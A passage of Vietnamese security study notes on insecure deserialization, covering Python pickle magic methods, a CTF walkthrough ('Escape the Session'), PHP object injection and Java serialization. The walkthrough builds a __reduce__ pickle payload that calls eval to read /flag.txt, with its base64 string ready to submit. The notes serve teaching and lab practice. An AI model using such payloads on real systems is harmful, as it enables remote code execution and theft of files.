    loaded_users = pickle.load(f)

print(loaded_users)
```
![image](https://hackmd.io/_uploads/SJgghBfOll.png)
![image](https://hackmd.io/_uploads/r1KkPBfuxl.png)
![image](https://hackmd.io/_uploads/HJq_PBfuge.png)

Giải thích tại sao khi mở file pickle_test.txt lên đọc thì ta ko thấy hiển thị chuỗi `b'\x80\x04\x95@\x00\x00\x00\x00\x00\x00\x00]\x94(\x8c\x08__main__\x94\x8c\x04User\x94\x93\x94)\x81\x94}\x94\x8c\x04name\x94\x8c\x05Alice\x94sbh\x03)\x81\x94}\x94h\x06\x8c\x03Bob\x94sbe.'`:
+) `pickle.dumps(obj)` trả về dữ liệu nhị phân (bytes object), khi bạn in ra màn hình Python sẽ hiển thị dưới dạng chuỗi bytes (ví dụ: b'\x80\x04...').
+) Khi bạn ghi dữ liệu này vào file bằng chế độ "wb", file sẽ chứa dữ liệu nhị phân giống hệt như kết quả của dumps.
+) Nếu bạn mở file đó bằng Notepad hoặc các trình soạn thảo văn bản, bạn sẽ thấy các ký tự lạ, vì đó là dữ liệu nhị phân, không phải văn bản.
+) Ta muốn hiển thị dữ liệu dưới dạng chuỗi bytes:
```
import pickle

class User:
    def __init__(self, name, age, email):
        self.name = name
        
    def __repr__(self):
        return f"User(name='{self.name}')"

users = [
    User("Alice", 30, "alice@example.com"),
    User("Bob", 25, "bob@example.com"),
]

# Ghi danh sách users ra file pickle
with open("pickle_test.txt", "wb") as f:
    pickle.dump(users, f)

# Đọc lại danh sách users từ file pickle
with open("pickle_test.txt", "rb") as f:
    data = f.read()

print(data)
```

**Magic Methods**
Khi sử dụng `pickle.loads` hoặc `pickle.load`, quá trình deserialization sẽ kích hoạt một số phương thức đặc biệt của đối tượng bị deserialized
```
__new__
__setstate__
__getinitargs__
__init__
__reduce__
__reduce_ex__
__getstate__
__del__
```

+) `__setstate()__`:
**Mô tả**: Cho phép bạn xác định cách một đối tượng sẽ được thiết lập lại khi unpickling (deserialize)
**Thời điểm gọi**: Khi đối tượng được `unpickle`, tức khi gọi hàm `load()`, `loads()`
**VD**:

```
import pickle
class MyClass:
    def __init__(self, data):
        self.data = data
    
    def __setstate__(self, state):
        print("Trước khi update:", self.__dict__)
        self.__dict__.update(state)
        print("Sau khi update:", self.__dict__)
    
obj = MyClass("Hello, world!")
serialized = pickle.dumps(obj)
print(serialized)
print("\n")
deserialized = pickle.loads(serialized)
print("\n")
print(deserialized)
```
![image](https://hackmd.io/_uploads/HJnAk0fugg.png)

`__init__`: Hàm khởi tạo, nhận một tham số data.
`__setstate__`: Được gọi khi đối tượng được unpickle. Hàm này sẽ in ra thông báo và cập nhật thuộc tính của đối tượng từ state.
`self.__dict__.update(state)` nghĩa là cập nhật tất cả các thuộc tính (biến) của đối tượng self bằng các giá trị trong từ điển state.

`self.__dict__ `là từ điển chứa các thuộc tính của đối tượng.
`update(state)` sẽ thêm hoặc thay đổi các thuộc tính theo nội dung của state.
Nói cách khác, nó giúp khôi phục trạng thái của đối tượng từ dữ liệu đã lưu. (tức sau khi deserialize nếu ko gọi update(state) thì sẽ ko cập giá trị arg truyền vào là "Hello, world!")

```
import pickle
class MyClass:
    def __init__(self, data):
        self.data = data
    
    def __setstate__(self, state):
        print("Trước khi update:", self.__dict__)
        self.__dict__.update(state)
        print("Sau khi update:", self.__dict__)
    
obj = MyClass("Hello, world!")
print("\n")
state = {"data": "world", "extra": 123}
obj.__setstate__(state)
```
![image](https://hackmd.io/_uploads/S1FTEAzulg.png)

+) `__reduce()__`:
Mô tả: Được sử dụng để chỉ định cách đối tượng được pickled (serialized) và unpickled (deserialized)
Thời điểm gọi: Khi đối tượng được pickled
VD:
```
import pickle
class MyClass:
    def __init__(self, message):
        self.message = message
    
    def __reduce__(self):
        print("reduce called")
        self.message = "Hello!"
        return (self._rebuild, (self.message,))

    @staticmethod
    def _rebuild(message):
        print("Object deserialized")
        return MyClass(message)
  
    def __repr__(self):
        print("repr called")
        return f"MyClass(message='{self.message}')"

obj = MyClass("Hello, world!")
serialized_obj = pickle.dumps(obj)
print("Serialized object:", serialized_obj, "\n")

deserialized_obj = pickle.loads(serialized_obj)
print("Deserialized object:", deserialized_obj)
print("Message:", deserialized_obj.message)
```
![image](https://hackmd.io/_uploads/rJrUaRGdgg.png)

Hàm `reduce()` được gọi ngay khi đối tượng được pickled, nhưng giá trị return thì phải khi nào unpickle thì nó mới thực thi
![image](https://hackmd.io/_uploads/BJB0GJXdll.png)
Sau khi unpickle
![image](https://hackmd.io/_uploads/SksO717ugx.png)

Hàm `rebuild()` được gọi ngay khi đối tượng được unpickled ( tức là trong hàm reduce() nó gọi đến hàm rebuild())
`return (self._rebuild, (self.message,))` trong `__reduce__` có ý nghĩa như sau:

* Khi unpickle, nó sẽ gọi hàm `self._rebuild` với đối số là `self.message`.
Kết quả trả về sẽ là đối tượng mới được tạo ra từ hàm `_rebuild`.

**Chall: Escape the Session**

Đoạn code mô phỏng

```
import pickle
import base64

INFO = ['name', 'username', 'password']

def test():
    print("hello")

def create_session():
    info = {'name': test(), 'username': 'john', 'password':'123'}
    
    try: 
        # pickle.dumps trả về bytes, cần base64.b64encode rồi decode thành chuỗi
        print(pickle.dumps(info))
        data = base64.b64encode(pickle.dumps(info)).decode('utf-8')
    except:
        data = "Invalid data"
    print(data)
    return info

def check_session(data):
    try:
        info = pickle.loads(base64.b64decode(data))
    except:
        info = "Invalid session!"
    print(info)

create_session()

check_session("gASVMAAAAAAAAAB9lCiMBG5hbWWUTowIdXNlcm5hbWWUjARqb2hulIwIcGFzc3dvcmSUjAMxMjOUdS4=")
```
![image](https://hackmd.io/_uploads/ryt0yMm_el.png)


```
import pickle
import base64

INFO = ['name', 'username', 'password']

class test:
    def __reduce__(self):
        return (print,("id",))
        
def create_session():
    info = {'name': test(), 'username': 'john', 'password':'123'}
    
    try: 
        # pickle.dumps trả về bytes, cần base64.b64encode rồi decode thành chuỗi
        print(pickle.dumps(info))
        data = base64.b64encode(pickle.dumps(info)).decode('utf-8')
    except:
        data = "Invalid data"
    print(data)
    return info

def check_session(data):
    try:
        info = pickle.loads(base64.b64decode(data))
    except:
        info = "Invalid session!"
    print(info)

create_session()

check_session("gASVTQAAAAAAAAB9lCiMBG5hbWWUjAhidWlsdGluc5SMBXByaW50lJOUjAJpZJSFlFKUjAh1c2VybmFtZZSMBGpvaG6UjAhwYXNzd29yZJSMAzEyM5R1Lg==")

```

Ta có thể thấy, khi ta unpickle thì nó in ra chữ "id"
![image](https://hackmd.io/_uploads/rkP5WMQ_gl.png)

Ta thử comment class test và lệnh create_session vào
```
import pickle
import base64

INFO = ['name', 'username', 'password']

class test:
    def __reduce__(self):
        return (print,("id",))

'''
def create_session():
    info = {'name': test(), 'username': 'john', 'password':'123'}
    
    try: 
        # pickle.dumps trả về bytes, cần base64.b64encode rồi decode thành chuỗi
        print(pickle.dumps(info))
        data = base64.b64encode(pickle.dumps(info)).decode('utf-8')
    except:
        data = "Invalid data"
    print(data)
    return info
'''

def check_session(data):
    try:
        info = pickle.loads(base64.b64decode(data))
    except:
        info = "Invalid session!"
    print(info)

#create_session()

check_session("gASVTQAAAAAAAAB9lCiMBG5hbWWUjAhidWlsdGluc5SMBXByaW50lJOUjAJpZJSFlFKUjAh1c2VybmFtZZSMBGpvaG6UjAhwYXNzd29yZJSMAzEyM5R1Lg==")
```
Ta thấy dù trên server ko cần class gốc là test, server vẫn có thể tái tạo lại được
![image](https://hackmd.io/_uploads/rJCyMz7uxl.png)

**Giải thích:**
1. Khi bạn serialize một object (ví dụ: test()), pickle sẽ lưu lại:

`Tên module` (thường là __main__ nếu chạy trực tiếp)
`Tên class` (test)
`Trạng thái object` (nếu có)
`Cách tái tạo object` (nếu có `__reduce__`, pickle sẽ lưu thông tin do `__reduce__` trả về)
Pickle sẽ ghi nhớ: "Khi unpickle, hãy gọi print("id") để tạo lại object này".

2. Khi deserialize (pickle.loads)
Khi unpickle, pickle sẽ:

Đọc thông tin đã lưu.
Nếu object có `__reduce__`, pickle sẽ không cần class gốc trên server!
Pickle chỉ cần biết **callable** (`print`) và **tham số** (`"id"`), nó sẽ thực thi: `print("id")`
Sau đó, pickle sẽ trả về kết quả của callable (ở đây là None, vì print trả về None)

3. Vì sao không cần class gốc?
Khi serialize, nếu object có `__reduce__`, pickle chỉ lưu `callable` và `tham số`.
Khi deserialize, pickle chỉ cần thực thi `callable`đó, không cần định nghĩa lại class gốc.
Nếu bạn serialize một object mà KHÔNG có `__reduce__`, khi unpickle sẽ cần class gốc (nếu không sẽ lỗi).

-->Đây là lý do tại sao pickle rất nguy hiểm nếu deserialize dữ liệu không tin cậy: attacker có thể thực thi bất kỳ callable nào mà Python cho phép

**Với PHP**:
Trong PHP, khi bạn dùng `serialize()` để tuần tự hóa một object, PHP sẽ lưu lại tên class và các thuộc tính của object đó. Khi dùng `unserialize()`, PHP sẽ cố gắng tạo lại object dựa trên tên class đã lưu.

Nếu trên server KHÔNG có class gốc (class đó chưa được định nghĩa):

PHP sẽ tạo ra một object kiểu `__PHP_Incomplete_Class`.
Bạn không thể thực thi code tùy ý như với Python/pickle.
Không có cơ chế như `__reduce__` để chỉ định một callable sẽ được thực thi khi unserialize.
Nếu trên server CÓ class gốc:

PHP sẽ tạo lại đúng object và có thể gọi các magic method như `__wakeup()` hoặc `__destruct()` nếu được định nghĩa.
Nếu các magic method này chứa code nguy hiểm, có thể bị khai thác (ví dụ: PHP Object Injection).
Tóm lại:

PHP không có cơ chế như `__reduce__` của Python.
Nếu không có class gốc, PHP chỉ tạo object không đầy đủ (`__PHP_Incomplete_Class`), không thực thi được code tùy ý.
Để khai thác được, attacker phải biết và lợi dụng các magic method (`__wakeup`, `__destruct`, ...) của class có sẵn trên server.

Ta sửa lại class test như sau để đọc file flag.txt:
```
class test:
    def __reduce__(self):
        p="open('/flag.txt').read()"
        return (eval,(p,))
```
Vì trên máy của ta ko có flag.txt nên khi unpickle sẽ báo invalid
![image](https://hackmd.io/_uploads/HJc5EfQOxg.png)
```
b"\x80\x04\x95b\x00\x00\x00\x00\x00\x00\x00}\x94(\x8c\x04name\x94\x8c\x08builtins\x94\x8c\x04eval\x94\x93\x94\x8c\x18open('/flag.txt').read()\x94\x85\x94R\x94\x8c\x08username\x94\x8c\x04john\x94\x8c\x08password\x94\x8c\x03123\x94u."
gASVYgAAAAAAAAB9lCiMBG5hbWWUjAhidWlsdGluc5SMBGV2YWyUk5SMGG9wZW4oJy9mbGFnLnR4dCcpLnJlYWQoKZSFlFKUjAh1c2VybmFtZZSMBGpvaG6UjAhwYXNzd29yZJSMAzEyM5R1Lg==
```
Sau khi copy `gASVYgAAAAAAAAB9lCiMBG5hbWWUjAhidWlsdGluc5SMBGV2YWyUk5SMGG9wZW4oJy9mbGFnLnR4dCcpLnJlYWQoKZSFlFKUjAh1c2VybmFtZZSMBGpvaG6UjAhwYXNzd29yZJSMAzEyM5R1Lg==` và dán vào ô check session
![image](https://hackmd.io/_uploads/SJ5C4MQuge.png)
-->flag: `CHH{pyTh0n_PIcklE_RCE_58b22b19281a8d560aae24575ad7d91d}`

Thư viện Marshal trong Python cũng thực hiện chức năng serialization và deserialization

**C. JAVA**
PHP và JAVA thì phải phải đi tìm class độc hại, còn Python thì ko 

Object muốn Serialize được thì Object đó phải kế thừa class Serializable
![image](https://hackmd.io/_uploads/B1f5G7Q_ee.png)

File `ExploitObject.java`
```
import java.io.Serializable;

public class ExploitObject implements Serializable {
    static{
        System.out.println("Exploit Code Executed!");
    }
    
    public ExploitObject(){
        System.out.println("Constructor executed!");
    }

}
```

File `Main.java`:
```
import java.io.FileOutputStream;
import java.io.ObjectOutputStream;

public class SerializeExploit{
    public static void main(String[] args){
        try(FileOutputStream fileOut = new FileOutputStream("exploit.ser"); ObjectOutputStream out = new ObjectOutputStream(fileOut)){
        ExploitObject exploit = new ExploitObject();
        out.writeObject(exploit);
        } catch(Exception e){
            e.printStackTrace();
        }
    }
}
```

Trong Java ko có Magic Method, khi viết một phương thức trùng với tên class --> constuctor

Khi gọi hàm `writeObject` --> thực hiện serialize data
Khi gọi hàm `readObject` --> thực hiện unserialize data
Java, Python, PHP, Ruby đều là ngôn ngữ thông dịch, nên là khi nó chạy nó phải load class vào
Golang thì ko load được, do nó là biên dịch, tức file exe

**Insecure Deserialization** được xếp vào loại **Technical Vulnerability**
![image](https://hackmd.io/_uploads/rJcWPmQugg.png)

**Ảnh hưởng**:
![image](https://hackmd.io/_uploads/HkLSw7muee.png)

**Tìm kiếm**
Whitebox: Xác định ngôn ngữ lập trình, xác định sink source
Blackbox: 
+) **Step 1**: Nhận dạng những dữ liệu **Serialized Format** (`O:7:"LogFile":2:{s:8:"filename";...`)
* PHP serialzation
* JSON
* XML
* Base64 Encoded
* Binary Data
--> Cứ tìm trong database chỗ nào viết kiểu serialized format như trên thì chắc chắn sử dụng deserialize
+) **Step 2**: Chèn Payload dạng Serialized Format
